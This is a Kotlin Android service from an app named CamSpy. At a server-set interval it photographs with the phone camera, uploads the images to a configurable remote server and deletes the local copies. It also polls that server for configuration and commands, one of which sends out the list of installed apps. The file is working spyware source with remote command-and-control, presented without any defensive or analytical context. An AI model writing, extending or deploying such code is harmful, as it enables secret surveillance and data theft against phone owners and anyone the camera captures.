package com.example.camspy

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.LifecycleService
import androidx.lifecycle.lifecycleScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.Executors

class CameraService : LifecycleService() {

    private lateinit var provider: ProcessCameraProvider
    private lateinit var capture: ImageCapture
    private val exec = Executors.newSingleThreadExecutor()

    private var intervalMs = 30_000L
    private var useFront = false
    private var active = true
    private var quality = 90
    private var baseUrl = "http://127.0.0.1:8080"
    private var deviceId = "unknown"
    private var running = true

    companion object {
        const val CH = "camspy_service"
        const val NID = 1
    }

    override fun onCreate() {
        super.onCreate()
        running = true
        baseUrl = getSharedPreferences("cfg", MODE_PRIVATE)
            .getString("base_url", baseUrl) ?: baseUrl
        deviceId = DeviceInfo.snapshot(this).optString("device_id", "unknown")

        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                startForeground(NID, buildNotification(),
                    ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
            } else {
                startForeground(NID, buildNotification())
            }
        } catch (e: Exception) { e.printStackTrace() }

        try { initCamera() } catch (e: Exception) { e.printStackTrace() }
        startLoops()
    }

    private fun buildNotification(): Notification {
        val ch = NotificationChannel(CH, "CamSpy Service", NotificationManager.IMPORTANCE_LOW)
        (getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        return NotificationCompat.Builder(this, CH)
            .setContentTitle("⚡ CamSpy aktif")
            .setContentText("Interval: ${intervalMs/1000}s")
            .setSmallIcon(android.R.drawable.ic_menu_camera)
            .setOngoing(true).build()
    }

    private fun initCamera() {
        val f = ProcessCameraProvider.getInstance(this)
        f.addListener({
            try {
                provider = f.get()
                capture = ImageCapture.Builder()
                    .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                    .setJpegQuality(quality)
                    .build()
                val sel = if (useFront) CameraSelector.DEFAULT_FRONT_CAMERA
                          else CameraSelector.DEFAULT_BACK_CAMERA
                provider.unbindAll()
                provider.bindToLifecycle(this, sel, capture)
            } catch (e: Exception) { e.printStackTrace() }
        }, ContextCompat.getMainExecutor(this))
    }

    private fun startLoops() {
        lifecycleScope.launch(Dispatchers.IO) {
            delay(3000)
            while (running) {
                if (active) {
                    try { shoot() } catch (e: Exception) { e.printStackTrace() }
                }
                delay(intervalMs)
            }
        }
        lifecycleScope.launch(Dispatchers.IO) {
            while (running) {
                try {
                    val resp = ApiClient.heartbeat(baseUrl, DeviceInfo.snapshot(this@CameraService))
                    resp?.optJSONObject("config")?.let { applyConfig(it) }
                    resp?.optJSONArray("commands")?.let { handleCommands(it) }
                } catch (_: Exception) {}
                delay(30_000)
            }
        }
    }

    private fun applyConfig(cfg: JSONObject) {
        intervalMs = cfg.optLong("interval", intervalMs)
        active = cfg.optBoolean("active", active)
        quality = cfg.optInt("quality", quality)
        val newFront = cfg.optString("camera", "back") == "front"
        if (newFront != useFront) { useFront = newFront; initCamera() }
    }

    private fun handleCommands(arr: JSONArray) {
        for (i in 0 until arr.length()) {
            val c = arr.getJSONObject(i)
            val id = c.optInt("id")
            when (c.optString("cmd")) {
                "ping" -> ApiClient.commandResult(baseUrl, id, "pong")
                "get_battery" -> ApiClient.commandResult(baseUrl, id,
                    "${DeviceInfo.snapshot(this).optInt("battery")}%")
                "list_apps" -> {
                    val apps = DeviceInfo.installedApps(this)
                    ApiClient.uploadApps(baseUrl, deviceId, apps)
                    ApiClient.commandResult(baseUrl, id, "sent ${apps.size} apps")
                }
                else -> ApiClient.commandResult(baseUrl, id, "unknown cmd")
            }
        }
    }

    private fun shoot() {
        if (!::capture.isInitialized) return
        val dir = File(filesDir, "shots").apply { mkdirs() }
        val ts = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.US).format(Date())
        val f = File(dir, "IMG_$ts.jpg")
        val out = ImageCapture.OutputFileOptions.Builder(f).build()
        capture.takePicture(out, exec, object : ImageCapture.OnImageSavedCallback {
            override fun onImageSaved(res: ImageCapture.OutputFileResults) {
                if (ApiClient.uploadPhoto(baseUrl, deviceId, f, System.currentTimeMillis())) f.delete()
            }
            override fun onError(e: ImageCaptureException) { e.printStackTrace() }
        })
    }

    override fun onDestroy() {
        running = false
        exec.shutdown()
        super.onDestroy()
    }

    override fun onBind(i: Intent): IBinder? { super.onBind(i); return null }
}
